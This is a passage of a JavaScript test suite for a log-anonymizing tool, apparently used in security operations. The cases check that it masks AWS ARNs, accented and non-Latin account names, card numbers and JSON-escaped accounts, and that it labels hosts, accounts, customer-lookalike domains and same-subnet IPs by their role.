    input: 'User: svc-scan\narn:aws:iam::123456789012:user/svc-scan', gone: ['123456789012', 'svc-scan'], must: [/^arn:aws:iam::CLOUD_\d+:user\/USER_\d+$/m] },
  { name: '1155.3 a bare principal ARN (:root): the account a CLOUD token',
    input: 'principal arn:aws:iam::123456789012:root', gone: ['123456789012'], must: [/^principal arn:aws:iam::CLOUD_\d+:root$/] },
  { name: '1155.4 a Lambda ARN whose function is a learned host: the account a CLOUD token, the function the host\'s token',
    input: 'Hostname: web-01\narn:aws:lambda:us-east-1:123456789012:function:web-01', gone: ['123456789012', 'web-01'],
    check: o => { const h = (o.match(/^Hostname: (HOST_\d+)$/m) || [])[1]; return h && new RegExp('^arn:aws:lambda:us-east-1:CLOUD_\\d+:function:' + h + '$', 'm').test(o) ? '' : 'host ' + h; } },
  { name: '1155.5 an EC2 ARN whose instance is a learned host', input: 'Hostname: prod-web\narn:aws:ec2:us-east-1:123456789012:instance/prod-web', gone: ['123456789012', 'prod-web'] },
  { name: '1155.6 near misses: an AWS-managed policy, a 12-digit order number, an S3 ARN with no account, a number of another length',
    input: 'policy arn:aws:iam::aws:policy/AdministratorAccess\norder 123456789012 shipped', exact: true },
  { name: '1155.7 the ARNs masked before keep their shape (GovCloud role, STS session, KMS key)',
    input: 'role arn:aws-us-gov:iam::123456789012:role/Admin\nsession arn:aws:sts::123456789012:assumed-role/Admin/jroe\nkms arn:aws:kms:us-east-1:123456789012:key/11111111-2222-3333-4444-555555555555',
    gone: ['123456789012'], must: [/^role arn:aws-us-gov:iam::CLOUD_\d+:role\/CLOUD_\d+$/m, /^session arn:aws:sts::CLOUD_\d+:assumed-role\//m, /^kms arn:aws:kms:us-east-1:CLOUD_\d+:key\//m] },
  { name: '1155.8 an accented account in DOMAIN\\user: DOMAIN_01\\USER_01, also on a command line and after a label',
    input: 'certutil.exe -u CONT\\lucía.peretz cmd\nUser: CONT\\lucía.peretz', gone: ['lucía', 'peretz', 'CONT\\'],
    check: o => { const a = o.match(/DOMAIN_\d+\\USER_\d+/g) || []; return a.length === 2 && a[0] === a[1] ? '' : 'pairs ' + a.join(' '); }, roundTrip: true },
  { name: '1155.9 other non-ASCII letters in the user part: Greek, Cyrillic, Hebrew, a combining accent',
    input: 'logon CONTOSO\\Ελένη ok\nCORP\\Ольга logged on\nCONTOSO\\יוסי\nCORP\\jose\u0301', gone: ['Ελένη', 'Ольга', 'יוסי', 'jose'],
    must: [/^logon DOMAIN_\d+\\USER_\d+ ok$/m, /^DOMAIN_\d+\\USER_\d+ logged on$/m] },
  { name: '1155.10 key=value DOMAIN\\user with an accented account: split like an ASCII one', input: 'suser=FABR\\ångström act=allow',
    must: [/^suser=DOMAIN_\d+\\USER_\d+ act=allow$/] },
  { name: '1155.11 a profile folder with an accented name: the account', input: 'see C:\\Users\\Zoë\\AppData\\Local\nand /home/zoë/.ssh/id_rsa',
    gone: ['Zoë', 'zoë'], must: [/C:\\Users\\USER_\d+\\AppData\\Local/] },
  // Independent review round 1 (1.15.5): an accented address beside its DOMAIN\user account; a JSON escape read as DOMAIN\user; a card
  // after another number.
  { name: '1155.13 an accented address beside its DOMAIN\\user account: one USER token for both, nothing readable',
    input: 'logon CONT\\lucía.peretz\nmail lucía.peretz@cont.example', gone: ['luc', 'peretz'],
    check: o => { const a = (o.match(/^logon DOMAIN_\d+\\(USER_\d+)$/m) || [])[1]; return a && o.includes('mail ' + a) ? '' : 'two tokens'; }, roundTrip: true },
  { name: '1155.14 an address that starts with an accented letter, and Greek and Cyrillic local parts: one USER token each',
    input: 'mail élodie.martin@cont.example\nfrom Ελένη@cont.example and Ольга.k@cont.example', gone: ['lodie', 'martin', 'Ελένη', 'Ольга'],
    must: [/^mail USER_\d+$/m, /^from USER_\d+ and USER_\d+$/m] },
  { name: '1155.15 near miss: an accented word before an address stays a word', input: 'café jroe@contoso.example', must: [/^café USER_\d+$/] },
  { name: '1155.16 a JSON \\n before a password label is a line break: the password one-way, the JSON valid, no DOMAIN\\user',
    input: '{"msg":"note\\nPassword=Winter#2026","cfg":"x\\nclient_secret=Zq8!kd02Lx"}', gone: ['Winter', 'Zq8'], mustNot: [/DOMAIN_|USER_/],
    check: o => { try { JSON.parse(o); return ''; } catch (e) { return 'invalid JSON'; } } },
  { name: '1155.17 JSON \\t, \\r and \\u escapes stay; an account written CONTOSO\\\\jroe in JSON is still DOMAIN\\user',
    input: '{"m":"a\\tb\\r\\u0041x","user":"CONTOSO\\\\jroe"}', must: [/^\{"m":"a\\tb\\r\\u0041x","user":"DOMAIN_\d+\\\\USER_\d+"\}$/] },
  { name: '1155.18 a grouped card after other digits (a quantity, an IP, a SID\'s RID): CARD',
    input: 'Amount 7 4111 1111 1111 1111\nsrc 203.0.113.7 4111 1111 1111 1111\nSID S-1-5-21-3623811015-3361044348-30300820-1013 4111 1111 1111 1111\nqty 12 5500-0000-0000-0004 paid',
    gone: ['4111 1111', '5500-0000'], must: [/^Amount 7 CARD_\d+$/m, /^src 203\.0\.113\.7 CARD_\d+$/m, /-1013 CARD_\d+$/m, /^qty 12 CARD_\d+ paid$/m] },
  { name: '1155.19 near misses: a long grouped number, a Luhn-invalid one, an IBAN stay as before',
    input: 'call 0123 4567 8901 2345 67 now\nAmount 7 4111 1111 1111 1112\nIBAN DE45 4111 1111 1111 1111 21 for invoice',
    must: [/^call 0123 4567 8901 2345 67 now$/m, /^Amount 7 4111 1111 1111 1112$/m, /^IBAN IBAN_\d+ for invoice$/m] },
  // Independent review round 2 (1.15.5): a Hebrew prefix glued to an address; the accented account's bare form in prose; a one-backslash
  // account under an account key in JSON.
  { name: '1155.20 a Hebrew prefix glued to an address (with or without a hyphen or maqaf), or a one-letter Cyrillic one, stays outside its token: one token per address',
    input: 'שלחתי ל-jroe@cont.example וגם jroe@cont.example\nראיתי בjroe@cont.example ומ־jroe@cont.example\nוכש-élodie.martin@cont.example ו-élodie.martin@cont.example\nк-jroe@cont.example',
    gone: ['jroe', 'lodie'], roundTrip: true,
    must: [/^שלחתי ל-USER_01 וגם USER_01$/m, /^ראיתי בUSER_01 ומ־USER_01$/m, /^וכש-USER_02 ו-USER_02$/m, /^к-USER_01$/m] },
  // Restore gives the person's name for the bare form ("Lucía Peretz"), as for its ASCII twin: one NAME token holds one original.
  { name: '1155.21 an accented account\'s bare form in prose is masked as its ASCII twin is (the person read from the address)',
    input: 'logon CONT\\lucía.peretz ok\nmail lucía.peretz@cont.example\nseen lucía.peretz again', gone: ['luc', 'peretz'],
    check: o => { const m = o.match(/^seen (NAME|USER)_\d+ again$/m); return m ? '' : 'the bare form is not masked'; } },
  { name: '1155.22 a one-backslash account under an account key in JSON is the account, masked whole, the JSON valid; elsewhere the escape stays',
    input: '{"Account":"CONT\\nadia","Owner":"FABR\\tomas","TargetUserName":"CONT\\rhea","msg":"x\\nadia"}', gone: ['CONT\\nadia', 'FABR\\tomas', 'CONT\\rhea'],
    must: [/^\{"Account":"USER_\d+","Owner":"USER_\d+","TargetUserName":"USER_\d+","msg":"x\\nadia"\}$/], roundTrip: true,
    check: o => { try { JSON.parse(o); return ''; } catch (e) { return 'invalid JSON'; } } },
  { name: '1155.12 near misses: accented folders and paths, a mutex, a registry key stay as written',
    input: 'Mutex Global\\Événement\nC:\\Users\\Public\\Documents\nD:\\Partage\\Équipe\\notes.txt\nHKLM\\SOFTWARE\\Société\nWindows NT\\Système\nréseau\\système\npath C:\\Données\\Équipe\\x.txt', exact: true },
];
const R13B = [
  // Hosts: a role word as the last word of the name (digits after it), anywhere for the unambiguous ones, Windows default names.
  { name: 'R13b.1 domain controllers: DC01, nyc-dc-02, RODC01; near misses dc1-sw01 (a switch in datacenter 1), dcim01, adc01',
    input: 'Host: DC01\nHost: nyc-dc-02\nHost: RODC01\nHost: dc1-sw01\nHost: dcim01\nHost: adc01',
    notes: [['DC01', 'domain controller'], ['nyc-dc-02', 'domain controller'], ['RODC01', 'domain controller']], noNote: ['dc1-sw01', 'dcim01', 'adc01'] },
  { name: 'R13b.1 SQL servers: SQL-PROD-03, nyc-sql02, mssql01; near misses sqlite01, mysql-lab01',
    input: 'Computer: SQL-PROD-03\nComputer: nyc-sql02\nComputer: mssql01\nComputer: sqlite01\nComputer: mysql-lab01',
    notes: [['SQL-PROD-03', 'SQL server'], ['nyc-sql02', 'SQL server'], ['mssql01', 'SQL server']], noNote: ['sqlite01', 'mysql-lab01'] },
  { name: 'R13b.1 Exchange, file and ADFS servers; near misses fs-nyc-01 (fs first) and nfs01',
    input: 'DeviceName: EXCH01\nDeviceName: nyc-exchange-01\nHostname: FS01\nHostname: nyc-fs-02\nHostname: fileserver01\nHostname: ADFS01\nHostname: adfs-prod-1\nHostname: fs-nyc-01\nHostname: nfs01',
    notes: [['EXCH01', 'Exchange server'], ['nyc-exchange-01', 'Exchange server'], ['FS01', 'file server'], ['nyc-fs-02', 'file server'], ['fileserver01', 'file server'], ['ADFS01', 'ADFS server'], ['adfs-prod-1', 'ADFS server']],
    noNote: ['fs-nyc-01', 'nfs01'] },
  { name: 'R13b.1 certificate authorities: CA01, pki-01, SUBCA01; near misses ca-tor-01 (a site in Canada), cam01, cache01',
    input: 'Hostname: CA01\nHostname: pki-01\nHostname: SUBCA01\nHostname: ca-tor-01\nHostname: cam01\nHostname: cache01',
    notes: [['CA01', 'certificate authority'], ['pki-01', 'certificate authority'], ['SUBCA01', 'certificate authority']], noNote: ['ca-tor-01', 'cam01', 'cache01'] },
  { name: 'R13b.1 web and other servers: web01, nyc-web-03, iis-prod-01, srv-app-12, abcde1srv042, app01, rds01, sql-web01 (two roles: server); near miss webcam01',
    input: 'Hostname: web01\nHostname: nyc-web-03\nHostname: iis-prod-01\nHostname: webcam01\nHostname: srv-app-12\nHostname: abcde1srv042\nHostname: app01\nHostname: rds01\nHostname: sql-web01',
    notes: [['web01', 'web server'], ['nyc-web-03', 'web server'], ['iis-prod-01', 'web server'], ['srv-app-12', 'server'], ['abcde1srv042', 'server'], ['app01', 'server'], ['rds01', 'server'], ['sql-web01', 'server']],
    noNote: ['webcam01'] },
  { name: 'R13b.1 workstations: WS-FIN-07, fin-lt-07, reception-pc, fin-laptop; near misses ws2019 (Windows Server), salt01, aws-prod-01, sql-dev-lt01 (two roles that disagree)',
    input: 'Hostname: WS-FIN-07\nHostname: fin-lt-07\nHostname: reception-pc\nHostname: fin-laptop\nHostname: ws2019\nHostname: salt01\nHostname: aws-prod-01\nHostname: sql-dev-lt01',
    notes: [['WS-FIN-07', 'workstation'], ['fin-lt-07', 'workstation'], ['reception-pc', 'workstation'], ['fin-laptop', 'workstation']], noNote: ['ws2019', 'salt01', 'aws-prod-01', 'sql-dev-lt01'] },
  { name: 'R13b.1 Windows default names, its 15-character shape: DESKTOP-AB12CD3 (seven) and LAPTOP-7QX2K9PL (eight) a personal machine; DESKTOP-FINANCE, LAPTOP-7QX2K9P and DESKTOP-7QX2K9PL (not Windows\' shape) a named workstation (review round 2)',
    input: 'Hostname: DESKTOP-AB12CD3\nHostname: LAPTOP-7QX2K9PL\nHostname: DESKTOP-FINANCE\nHostname: LAPTOP-7QX2K9P\nHostname: DESKTOP-7QX2K9PL',
    notes: [['DESKTOP-AB12CD3', 'personal machine (Windows default name)'], ['LAPTOP-7QX2K9PL', 'personal machine (Windows default name)'], ['DESKTOP-FINANCE', 'workstation'], ['LAPTOP-7QX2K9P', 'workstation'], ['DESKTOP-7QX2K9PL', 'workstation']] },
  { name: 'R13b.1 a host written with its domain (HOST_01.DOMAIN_01): the note on the host, none on its domain',
    input: 'Target host: dc01.corp.fabrikam.local\nHost: dc01.corp.fabrikam.local', notes: [['dc01', 'domain controller']], noNote: ['corp.fabrikam.local'] },
  { name: 'R13b.3 a host named by its role word alone (a Watch List term EXCHANGE = HOST): no note on it, nor on EXCH02, since "Exchange server" would spell a real value of the case',
    terms: 'EXCHANGE = HOST', input: 'DeviceName: EXCHANGE\nDeviceName: EXCH02', noNote: ['EXCHANGE', 'EXCH02'] },
  { name: 'R13b.3 near miss of the above: without the host EXCHANGE, EXCH02 is an Exchange server',
    input: 'DeviceName: EXCH02', notes: [['EXCH02', 'Exchange server']] },
  // Accounts: a word of the account's name; shared mailboxes by their whole local part; guests by #EXT#.
  { name: 'R13b.2 service and admin accounts: svc_backup, sql-svc, svc.reports, adm-jroe, jroe.admin, admin_jroe, svc-admin01 (a service account: "admin" there is no handle\'s); near misses svetlana.k, adams, admiral.k',
    input: 'User: svc_backup\nUser: sql-svc\nUser: svc.reports\nUser: svetlana.k\nUser: adm-jroe\nUser: jroe.admin\nUser: admin_jroe\nUser: adams\nUser: admiral.k\nUser: svc-admin01',
    notes: [['svc_backup', 'service account'], ['sql-svc', 'service account'], ['svc.reports', 'service account'], ['adm-jroe', 'admin account'], ['jroe.admin', 'admin account'], ['admin_jroe', 'admin account'], ['svc-admin01', 'service account']],
    noNote: ['svetlana.k', 'adams', 'admiral.k'] },
  { name: 'R13b.2 an account and its address share one token and one note (adm-jroe, adm-jroe@contoso.example)',
    input: 'User: adm-jroe\nUPN: adm-jroe@contoso.example', notes: [['adm-jroe', 'admin account']] },
  { name: 'R13b.2 a guest UPN linked to the guest\'s own address: "guest account (#EXT#) of" that address\'s token (Naor\'s decision of 9 Nov 2026)',
    input: 'Upn: jane.doe_fabrikam.example#EXT#@contoso.onmicrosoft.com\nMail: jane.doe@fabrikam.example',
    notes: [['jane.doe_fabrikam.example#EXT#@contoso.onmicrosoft.com', 'guest account (#EXT#) of {jane.doe@fabrikam.example}']], noNote: ['jane.doe@fabrikam.example'] },
  { name: 'R13b.2 a guest UPN alone, and the own address in the next paste: "guest account (#EXT#)", then linked',
    pre: ['TargetUpn: omar.haddad_wingtip.example#EXT#@contoso.onmicrosoft.com'], input: 'InitUpn: omar.haddad_wingtip.example#EXT#@contoso.onmicrosoft.com\nFrom: omar.haddad@wingtip.example',
    notes: [['omar.haddad_wingtip.example#EXT#@contoso.onmicrosoft.com', 'guest account (#EXT#) of {omar.haddad@wingtip.example}']] },
  { name: 'R13b.2 a guest UPN with no own address in the case: "guest account (#EXT#)"; a URL-encoded one too',
    input: 'TargetUpn: omar.haddad_wingtip.example#EXT#@contoso.onmicrosoft.com\nlink: /users?upn=lena.berg_wingtip.example%23EXT%23%40contoso.onmicrosoft.com',
    notes: [['omar.haddad_wingtip.example#EXT#@contoso.onmicrosoft.com', 'guest account (#EXT#)'], ['lena.berg_wingtip.example%23EXT%23%40contoso.onmicrosoft.com', 'guest account (#EXT#)']] },
  { name: 'R13b.2 shared mailboxes: info@, it-support@, soc@; near misses infosec.lead@, dana.support@, noreply@',
    input: 'From: info@fabrikam.example\nTo: it-support@fabrikam.example\nCc: soc@fabrikam.example\nCc: infosec.lead@fabrikam.example\nCc: dana.support@fabrikam.example\nCc: noreply@fabrikam.example',
    notes: [['info@fabrikam.example', 'shared mailbox'], ['it-support@fabrikam.example', 'shared mailbox'], ['soc@fabrikam.example', 'shared mailbox']],
    noNote: ['infosec.lead@fabrikam.example', 'dana.support@fabrikam.example', 'noreply@fabrikam.example'] },
  { name: 'R13b.2 built-in accounts stay readable and get no token, so no note (Administrator, krbtgt)',
    input: 'Account Name: Administrator\nAccount Name: krbtgt\nUser: svc_sync', keep: ['Administrator', 'krbtgt'], notes: [['svc_sync', 'service account']] },
  // Domains that resemble the customer's: the kind of change from the fixed list, never the letters.
  { name: 'R13b.4 lookalikes of the customer\'s domain (Customer: Contoso, contoso.com): each kind of change of the approved list, one character added and missing too (decided at Naor\'s request, 9 Nov 2026); near misses: a subdomain, another company, two changes, two characters added',
    input: 'Customer: Contoso\nVisited contoso.com then c0ntoso.com, contosso.com, contso.com, con-toso.com, contoso-secure.com, securecontoso.com, mail.contoso.com, fabrikam.com, c0nt0so.com, contoso12.com',
    notes: [['c0ntoso.com', 'resembles {contoso.com} (one character changed)'], ['contosso.com', 'resembles {contoso.com} (one character added)'], ['contso.com', 'resembles {contoso.com} (one character missing)'], ['con-toso.com', 'resembles {contoso.com} (a hyphen added)'], ['contoso-secure.com', 'resembles {contoso.com} (a word added)'], ['securecontoso.com', 'resembles {contoso.com} (a word added)']],
    noNote: ['contoso.com', 'mail.contoso.com', 'fabrikam.com', 'c0nt0so.com', 'contoso12.com'] },
  { name: 'R13b q1 one character added or missing: senders at contso.com and contosso.com beside the employee\'s account get it (after a shared mailbox\'s kind)',
    input: 'Customer: Contoso\nUser: CONTOSO\\jroe\nFrom: billing@contso.com\nFrom: jroe@contosso.com',   // allow-real-looking (fictitious)
    notes: [['billing@contso.com', 'shared mailbox; address at a domain that resembles the name of {contoso} (one character missing)'], ['jroe@contosso.com', 'address at a domain that resembles the name of {contoso} (one character added)']] },   // allow-real-looking (fictitious)
  { name: 'R13b q1 near misses of a character added or missing: two characters added, one added and one changed, two missing; two unrelated short domains (a name under five letters); no sign of the customer; a NetBIOS name cut short (WOODG) and a character more or less',
    input: 'Customer: Contoso\nVisited contossoo.com, contossa.com, cntso.com\nCustomer: Nod Publishers\nVisited nodx.com and no.com\nUser: WOODG\\jroe\nVisited woodgr.com and wodg.com',
    noNote: ['contossoo.com', 'contossa.com', 'cntso.com', 'nodx.com', 'no.com', 'woodgr.com', 'wodg.com'] },
  { name: 'R13b r3.1 a customer name of five letters: a character missing or added gives no note (asko.com, taskos.com for Tasko; lume.com, lumens.com for Lumen); one character changed still does (t4sko.com)',
    input: 'Customer: Tasko\nUPNSuffix: tasko.com\nVisited asko.com and taskos.com and t4sko.com\nCustomer: Lumen\nVisited lume.com and lumens.com',
    notes: [['t4sko.com', 'resembles {tasko.com} (one character changed)']], noNote: ['tasko.com', 'asko.com', 'taskos.com', 'lume.com', 'lumens.com'] },
  { name: 'R13b r3.1 a customer name of six letters (TOKEN_NOTE_MIN_NAME_ADDED): a character missing and a character added each get their kind',
    input: 'Customer: Adatum\nVisited adatu.com and adatums.com', notes: [['adatu.com', 'resembles the name of {adatum} (one character missing)'], ['adatums.com', 'resembles the name of {adatum} (one character added)']] },
  { name: 'R13b q1 near miss: no sign of the customer, two domains a character apart (contoso.com, contosso.com) get no note',
    input: 'Visited contoso.com and contosso.com', noNote: ['contoso.com', 'contosso.com'] },
  { name: 'R13b q1 the exemptions of "one character changed": a label naming the exact domain means no note; a label naming only a subdomain does not cover it',
    input: 'Customer: Contoso\nUPNSuffix: contso.com\nVisited contso.com\nDnsDomain: corp.contosso.com\nVisited contosso.com', notes: [['contosso.com', 'resembles the name of {contoso} (one character added)']], noNote: ['contso.com', 'corp.contosso.com'] },
  { name: 'R13b.4 the customer known only by its organization: the note names the organization\'s token',
    input: 'Customer: Contoso\nDNS query for c0ntoso.com and contoso-login.com', notes: [['c0ntoso.com', 'resembles the name of {contoso} (one character changed)'], ['contoso-login.com', 'resembles the name of {contoso} (a word added)']] },
  { name: 'R13b.4 the customer known by its NetBIOS domain: "one character changed" and "a hyphen added" count; a word added does not (a NetBIOS name is often the domain cut short)',
    input: 'User: CONTOSO\\jroe logged on\nDNS query: c0ntoso.com and conto-so.com and contoso-hr.com', notes: [['c0ntoso.com', 'resembles the name of {contoso} (one character changed)'], ['conto-so.com', 'resembles the name of {contoso} (a hyphen added)']], noNote: ['contoso-hr.com'] },
  { name: 'R13b.4 the customer known by its Entra tenant; and a NetBIOS name cut short beside its own domain (WOODG, woodgrove.com): no note',
    input: 'Tenant: contoso.onmicrosoft.com\nDNS query: c0ntoso.com\nLogon: WOODG\\jroe from woodgrove.com', notes: [['c0ntoso.com', 'resembles the name of {contoso.onmicrosoft.com} (one character changed)']], noNote: ['woodgrove.com'] },
  { name: 'R13b.4 no sign of the customer: two domains a character apart get no note (which one is the customer\'s is not known)',
    input: 'DNS query: contoso.com and c0ntoso.com', noNote: ['contoso.com', 'c0ntoso.com'] },
  { name: 'R13b.4 an organization named like an everyday word (Orbis) and orbit.com: no note; orbls.com: one character changed',
    input: 'Customer: Orbis\nVisited orbit.com and orbls.com', notes: [['orbls.com', 'resembles the name of {orbis} (one character changed)']], noNote: ['orbit.com'] },
  { name: 'R13b.4 an address at a lookalike domain: "address at a domain that resembles"; after the account\'s kind for a shared mailbox; the customer\'s own addresses get none',
    input: 'Customer: Contoso\nDomain: contoso.example\nFrom: billing@c0ntoso.example\nFrom: jroe@c0ntoso.example\nTo: jroe@contoso.example',
    notes: [['billing@c0ntoso.example', 'shared mailbox; address at a domain that resembles {contoso.example} (one character changed)'], ['jroe@c0ntoso.example', 'address at a domain that resembles {contoso.example} (one character changed)']],
    noNote: ['jroe@contoso.example', 'contoso.example'] },
  { name: 'R13b.4 another top-level domain: the customer\'s domain labelled (UPNSuffix) and its name under another ending (review round 1: two tokens now)',
    input: 'UPNSuffix: contoso.com\nSeen contoso.com and contoso.de',
    notes: [['contoso.de', 'resembles {contoso.com} (another top-level domain)']], noNote: ['contoso.com'] },
  { name: 'R13b.4 near miss: two endings both labelled as the customer\'s get no note',
    input: 'UPNSuffix: contoso.com\nDnsDomain: contoso.de\nSeen contoso.com and contoso.de', noNote: ['contoso.com', 'contoso.de'] },
  { name: 'R13b.4 near miss: the customer\'s name under two endings, neither labelled: no note (which one is the customer\'s is not known)',
    input: 'Customer: Contoso\nSeen contoso.com and contoso.de', noNote: ['contoso.com', 'contoso.de'] },
  // Internal IPs in one /24.
  { name: 'R13b.5 internal IPs in one /24: the first names the others, each other names the first; another /24 and loopback get none',
    input: `src=${ip4(10, 1, 2, 3)} dst=${ip4(10, 1, 2, 77)} x=${ip4(10, 1, 2, 90)} other=${ip4(10, 1, 3, 9)} lo=${ip4(127, 0, 0, 1)} lo2=${ip4(127, 0, 0, 53)}`,
    notes: [[ip4(10, 1, 2, 3), 'same /24 subnet as {' + ip4(10, 1, 2, 77) + '}, {' + ip4(10, 1, 2, 90) + '}'], [ip4(10, 1, 2, 77), 'same /24 subnet as {' + ip4(10, 1, 2, 3) + '}'], [ip4(10, 1, 2, 90), 'same /24 subnet as {' + ip4(10, 1, 2, 3) + '}']],
    noNote: [ip4(10, 1, 3, 9), ip4(127, 0, 0, 1), ip4(127, 0, 0, 53)] },
  { name: 'R13b.5 the other IP of the subnet only in an earlier paste: still named',
    pre: [`a=${ip4(192, 168, 5, 10)}`], input: `b=${ip4(192, 168, 5, 11)}`, notes: [[ip4(192, 168, 5, 11), 'same /24 subnet as {' + ip4(192, 168, 5, 10) + '}']] },
  { name: 'R13b.5 eleven IPs in one /24: the first names eight and counts the rest',
    input: Array.from({ length: 11 }, (_, i) => `ip=${ip4(172, 16, 4, 10 + i)}`).join('\n'),
    notes: [[ip4(172, 16, 4, 10), 'same /24 subnet as ' + Array.from({ length: 8 }, (_, i) => '{' + ip4(172, 16, 4, 11 + i) + '}').join(', ') + ' and 2 more'], [ip4(172, 16, 4, 20), 'same /24 subnet as {' + ip4(172, 16, 4, 10) + '}']] },
  // Only tokens of the output; nothing for a value of an earlier paste that this output does not hold.
  { name: 'R13b only the tokens of this output get a note (DC01 of the earlier paste is not in it)',
    pre: ['Host: DC01'], input: 'Host: web01', notes: [['web01', 'web server']], noNoteAtAll: ['DC01'] },
  // Independent review of R13b, round 1 (r1.N, the review's item N). Each fails on the build the review read.
  // 1. The customer's own domains are never a lookalike: labelled as the customer's, or the domain of an address that belongs to an account.
  { name: 'R13b r1.1 the customer\'s own address beside its name under another ending (a bare Domain: label proves nothing): no note',
    input: 'Customer: Contoso\nDomain: contoso.co.uk\nFrom: jroe@contoso.com', noNote: ['jroe@contoso.com'] },   // allow-real-looking (Microsoft's fictitious contoso.com)
  { name: 'R13b r1.1 an attacker\'s contoso.co first, then the customer\'s address: no note on the address',
    input: 'Customer: Contoso\nPhish https://contoso.co/x\nFrom: jroe@contoso.com', noNote: ['jroe@contoso.com'] },   // allow-real-looking (fictitious)
  // Review round 2 (the run's chat under Naor's principle): an account sharing the address's handle, or linked to it, and a UPN's label
  // prove nothing (a BEC sender writes the employee's handle at a lookalike; a failed spray writes a UPN at it). The pattern is true; the AI decides.
  { name: 'R13b r1.1 amy.lee at contosogroup.com beside CONTOSO\\amy.lee, with a UPN label: "a word added" (review round 2: the handle and a UPN prove nothing)',
    input: 'User: CONTOSO\\amy.lee\nUPN: amy.lee@contosogroup.com\nCustomer: Contoso', notes: [['amy.lee@contosogroup.com', 'address at a domain that resembles the name of {contoso} (a word added)']] },   // allow-real-looking (fictitious)
  { name: 'R13b r1.1 the same with a Mail: label: "a word added" (review round 2: the link to the account proves nothing)',
    input: 'User: CONTOSO\\amy.lee\nMail: amy.lee@contosogroup.com\nCustomer: Contoso', notes: [['amy.lee@contosogroup.com', 'address at a domain that resembles the name of {contoso} (a word added)']] },   // allow-real-looking (fictitious)
  { name: 'R13b r1.1 an account\'s address under another ending than the labelled domain: "another top-level domain" (review round 2: the merge with the account proves nothing)',
    input: 'UPNSuffix: contoso.com\nUser: CONTOSO\\amy.lee\nMail: amy.lee@contoso.de', notes: [['amy.lee@contoso.de', 'address at a domain that resembles {contoso.com} (another top-level domain)']] },   // allow-real-looking (fictitious)
  { name: 'R13b r2.1 the classic BEC lookalike: the employee\'s handle at c0ntoso.com and a link there both get "one character changed"',
    input: 'Customer: Contoso\nUser: CONTOSO\\jroe signed in\nFrom: jroe@c0ntoso.com\nLink: https://c0ntoso.com/pay',   // allow-real-looking (fictitious)
    notes: [['jroe@c0ntoso.com', 'address at a domain that resembles the name of {contoso} (one character changed)'], ['c0ntoso.com', 'resembles the name of {contoso} (one character changed)']] },   // allow-real-looking (fictitious)
  { name: 'R13b r2.1 the employee\'s handle at contoso-pay.com: "a word added"',
    input: 'Customer: Contoso\nUser: CONTOSO\\jroe signed in\nFrom: jroe@contoso-pay.com', notes: [['jroe@contoso-pay.com', 'address at a domain that resembles the name of {contoso} (a word added)']] },   // allow-real-looking (fictitious)
  { name: 'R13b r2.1 a failed spray (UserPrincipalName: admin@c0ntoso.com) does not make c0ntoso.com the customer\'s: a later link gets "one character changed"',   // allow-real-looking (fictitious)
    pre: ['Customer: Contoso\nUserPrincipalName: admin@c0ntoso.com failed'], input: 'Link: https://c0ntoso.com/pay', notes: [['c0ntoso.com', 'resembles the name of {contoso} (one character changed)']] },   // allow-real-looking (fictitious)
  { name: 'R13b r2.1 a customer-domain label naming the exact domain still means no note (UPNSuffix: c0ntoso.com)',
    input: 'Customer: Contoso\nUPNSuffix: c0ntoso.com\nFrom: jroe@c0ntoso.com\nVisited c0ntoso.com', noNote: ['c0ntoso.com', 'jroe@c0ntoso.com'] },   // allow-real-looking (fictitious)
  { name: 'R13b r2.1 a label naming a subdomain (DnsDomain: corp.c0ntoso.com) covers "a word added", never "one character changed": c0ntoso.com gets it, contosogroup.com beside corp.contosogroup.com none',   // allow-real-looking (fictitious)
    input: 'Customer: Contoso\nDnsDomain: corp.c0ntoso.com\nFrom: x@corp.c0ntoso.com\nLink: https://c0ntoso.com/pay\nDnsDomain: corp.contosogroup.com\nVisited contosogroup.com',   // allow-real-looking (fictitious)
    notes: [['c0ntoso.com', 'resembles the name of {contoso} (one character changed)']], noNote: ['corp.c0ntoso.com', 'x@corp.c0ntoso.com', 'corp.contosogroup.com', 'contosogroup.com'] },   // allow-real-looking (fictitious)
  { name: 'R13b r1.1 the customer\'s labelled domain: its addresses get none; the same name under another ending, as a link and as a sender, gets "another top-level domain"',
    input: 'UPNSuffix: contoso.com\nPortal https://contoso.com/login\nPhish https://contoso.co/login\nFrom: jroe@contoso.com\nFrom: billing@contoso.co',   // allow-real-looking (fictitious)
    notes: [['contoso.co', 'resembles {contoso.com} (another top-level domain)'], ['billing@contoso.co', 'shared mailbox; address at a domain that resembles {contoso.com} (another top-level domain)']],   // allow-real-looking
    noNote: ['contoso.com', 'jroe@contoso.com'] },   // allow-real-looking
  // 2. A note never spells a real value, separators aside.
  { name: 'R13b r1.2 hosts SQL-SERVER, EXCHANGE-SERVER, ADFS_SERVER, FILESERVER and accounts admin-account, admin.account: no note (it would spell the value)',
    input: 'Hostname: SQL-SERVER\nHostname: EXCHANGE-SERVER\nHostname: ADFS_SERVER\nHostname: FILESERVER\nUser: admin-account\nUser: admin.account',
    noNote: ['SQL-SERVER', 'EXCHANGE-SERVER', 'ADFS_SERVER', 'FILESERVER', 'admin-account', 'admin.account'] },
  { name: 'R13b r1.2 a Watch List term service_account = USER in the case: no "service account" for svc_reports either',
    terms: 'service_account = USER', input: 'User: service_account\nUser: svc_reports', noNote: ['service_account', 'svc_reports'] },
  // 3. and 7. A role word counts only when no other word of the name says the machine is something else.
  { name: 'R13b r1.3 exchange-rate-svc, exch-rate-api, forex-exchange01, server-room-cam: no role; near misses payroll-sql01 and nyc-exch-02 keep theirs',
    input: 'Hostname: exchange-rate-svc\nHostname: exch-rate-api\nHostname: forex-exchange01\nHostname: server-room-cam\nHostname: payroll-sql01\nHostname: nyc-exch-02',
    notes: [['payroll-sql01', 'SQL server'], ['nyc-exch-02', 'Exchange server']], noNote: ['exchange-rate-svc', 'exch-rate-api', 'forex-exchange01', 'server-room-cam'] },
  { name: 'R13b r1.7 another device word: printer-dc, pos-ca, kiosk-www get no role',
    input: 'Hostname: printer-dc\nHostname: pos-ca\nHostname: kiosk-www', noNote: ['printer-dc', 'pos-ca', 'kiosk-www'] },
  // 4. Only Windows' own default shape.
  { name: 'R13b r1.4 DESKTOP-KIOSK01 and DESKTOP-PRINTER no note; DESKTOP-SALES01, DESKTOP-ADMIN01, DESKTOP-JSMITH01 a workstation, not a Windows default name',
    input: 'Hostname: DESKTOP-KIOSK01\nHostname: DESKTOP-SALES01\nHostname: DESKTOP-ADMIN01\nHostname: DESKTOP-PRINTER\nHostname: DESKTOP-JSMITH01',
